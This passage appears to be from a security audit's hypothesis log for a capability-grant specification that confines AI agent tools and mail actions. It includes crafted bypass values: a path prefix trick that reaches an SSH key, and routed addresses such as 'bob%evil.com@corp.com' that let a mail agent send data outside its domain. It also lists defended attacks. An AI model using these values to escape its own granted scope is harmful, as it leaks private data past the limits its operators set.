- **Phase-2 test idea:** Two activations with pos 100 then pos 20 (new journal_id); replay of a stale migration after the destination journal is reseeded.

### D-24 `resource_path` confinement: `prefix` has no segment boundary, and executed path equality is lexical
- **Anchors:** `registry/constraints.json:32-39` (`prefix`: "Exact code-point prefix match (canonical normalized paths …)"); `schemas/profile-agent.schema.json:6-17` (`NormalizedResourcePath`); `profiles/PROFILE-agent-v1.md:49-50` (`executed_resource_path` == `arguments.resource_path`).
- **Attack:** The grant has `where.resource_path {prefix:"/repo/src"}`. The invocation uses `resource_path="/repo/src-secrets/id_ed25519"` and the host reports the same `executed_resource_path`, so it is admitted. Separately, `/repo/src/link` is a symlink to `/etc`. The path is lexically normalized and equal, so whether "canonical" means realpath is unstated.
- **Property violated:** Filesystem scope of `agent/tool`.
- **Why the spec permits it:** The prefix predicate is not segment-aware (unlike PROFILE-artifact's `/`-boundary product prefixes), and the meaning of "canonical" is not defined.
- **Expected vs required:** Expected: segment-boundary prefix for path-typed arguments; `executed_resource_path` = `realpath` with a no-symlink-escape rule. Required by the text: code-point prefix.
- **Severity guess:** LOW-MEDIUM. Arguably a grant-authoring footgun, but invited by the registry description.
- **Phase-2 test idea:** Predicate-evaluation vector on `/repo/src-secrets/...`; inspect what the reference requires for `executed_resource_path`.

### D-25 `suffix` predicates on `to`/`sender_domain` have no label boundary; `SingleAddrSpec` allows routing characters
- **Anchors:** `registry/constraints.json:40-47` (`suffix` "Exact code-point suffix match (lowercase DNS domains, single addr-spec …)"); `schemas/profile-mail.schema.json:13-19` (`SingleAddrSpec` local part allows `%`, `!`, `/`, `=`); `profiles/PROFILE-mail-v1.md:80`.
- **Attack:** With `to {suffix:"corp.com"}`, `x@evilcorp.com` is admitted, so a mail agent exfiltrates. With `to {suffix:"@corp.com"}`, `bob%evil.com@corp.com` or `evil.com!bob@corp.com` is admitted, and relays honouring the percent hack or UUCP bang paths forward externally. With `sender_domain {suffix:"bank.com"}`, an attacker's `evilbank.com` mail falls inside a reader's scope.
- **Property violated:** Recipient-domain confinement of `mail/send` and `mail/read`.
- **Why the spec permits it:** Plain code-point suffix matching.
- **Expected vs required:** Expected: a DNS-label-boundary suffix (`== d` or `endswith("."+d)`), and forbid `%`/`!` in the local part. Required by the text: admitted.
- **Severity guess:** LOW.
- **Phase-2 test idea:** Predicate vectors for each string.

### Defended (no-exploit) observations
- K× shared-4-tuple amplification across parent caps (P_small/P_large, multi-key, multi-window): defeated by `pool_max(q) <= max_j` (`SPEC-06:108(a)`), per-pcap DP budgets (`:107`) and the depth-1 `max(0, root_cap − pool_max)` direct cap (`:69`).
- "Unbounded parent axis" (CL-2) widening via child-added `cost` keys: no amplification, because the parent is itself unbounded on that axis (`SPEC-06:108(c)`).
- Orphan pool or unmatched-window pool entries: rejected by two-way coverage (`SPEC-06:106`); duplicate pool tuples are rejected at Step 9b.5 (`:105`).
- Sibling or reorg-swapped child double-spending a row: the row account is keyed `(parent_grant_id, ordinal)` (`:69`), and one 0x01 spends each row coin (`:102`).
- Re-delegation loops or depth-3: the schema forbids `delegate` on children, `proof_path` has at most 2 entries, and `proof_path[0]` must carry `issuer` (`:94`, `:134`, `grant.schema.json` allOf).
- Child widening via window, `min_depth`, `not_after_unix`, `contract_id` add/drop, or presence downgrade: `:110-116`.
- `single_use` combined with `delegate`, and `executor_ref` combined with quotas/`single_use`/`delegate`: schema if/then plus `:45`, `:31`, `:164`.
- 1-block-reorg single-use double execution: Step 5.6(ii) (`:146`), `SINGLE_USE_CONSUMED` closure (`:148`), SPEC-02 §6.2 `ready_once`.
- A foreign 0x11 presentation bricking a legitimate single-use grant: non-closing `SEAL_SPENT` (`SPEC-02:312,317`).
- Future-dated single-use invocation pre-spent before recovery: caught by the height cutoff (`SPEC-06:217`).
- Receipt overrun, duplicate settlement keys, or own/row mismatch: Pass 0/1/2 (`:77-79`); refunding burned reservations after recovery → `INVOKE_REPLAY` (`:218`).
- Backup-restore and equal-position fork *detection*: witness ahead → `JOURNAL_FENCED`; Pending completion verifies `journal_commit_step` (`:212-214`). Cross-chain journal reuse is caught by `chain_scope` (`:214(1)`).
- Session resurrection after close or expiry, cross-session token reuse, quota widening on extend, extender overwriting the opener seal: `:186-188`.
- Bearer sessions on `single_use`/`window_only`, and `agent/guardian-message` via bearer: `:185`; `actions.json:237`.
- `mail/read` folder bypass via foreign `message_id` or forged `folder`: server-observed `actual_message_meta` equality (`PROFILE-mail:86`).
- `mail/send` header injection via CR in `subject`: wire bans code points `< U+0020` (`SPEC-01:211`). Multi-recipient `to`: `SingleAddrSpec`. Body swap: digest and size binding (`PROFILE-mail:87`; `SPEC-06:193`).
- Prefix/suffix narrowing type confusion on `uint53` arguments: D27-FORK-2 (`SPEC-01:185`).
- Stale migration by a re-registered holder or source name, and cross-label replay: registrations are in the watermark key, and labels are bound (`SPEC-07:36,42-43`).
- `SealVout` linkage overflow: `SealVout <= 0xFFFFFFFE` on revocable, single-use and predecessor seals (`common.schema.json` `SealVout`; `SPEC-06:101`). Row/stop uint32 overflow: `:100`.
- Hiding normative edits inside RC→final label normalization: exact single-occurrence replacement plus JSON validity (`CONFORMANCE:86-91`). Gitlink/symlink smuggling in the promotion diff: `120000`/`160000` banned (`:70`).
- Signer-file wildcards, `cert-authority`, `ssh-rsa`, torsion or identity Ed25519 keys, and in-file sk aliases: `CONFORMANCE:107`. `refs/tags/origin/*` shadow tags: `:68`.
- Executor-ref double-spend of quotas: `executor_ref` is forbidden with quotas or mutation (`SPEC-06:31`; `actions.json`).

---

*End of Phase-1 hypotheses. Committed before any file under `tools/` was opened.*
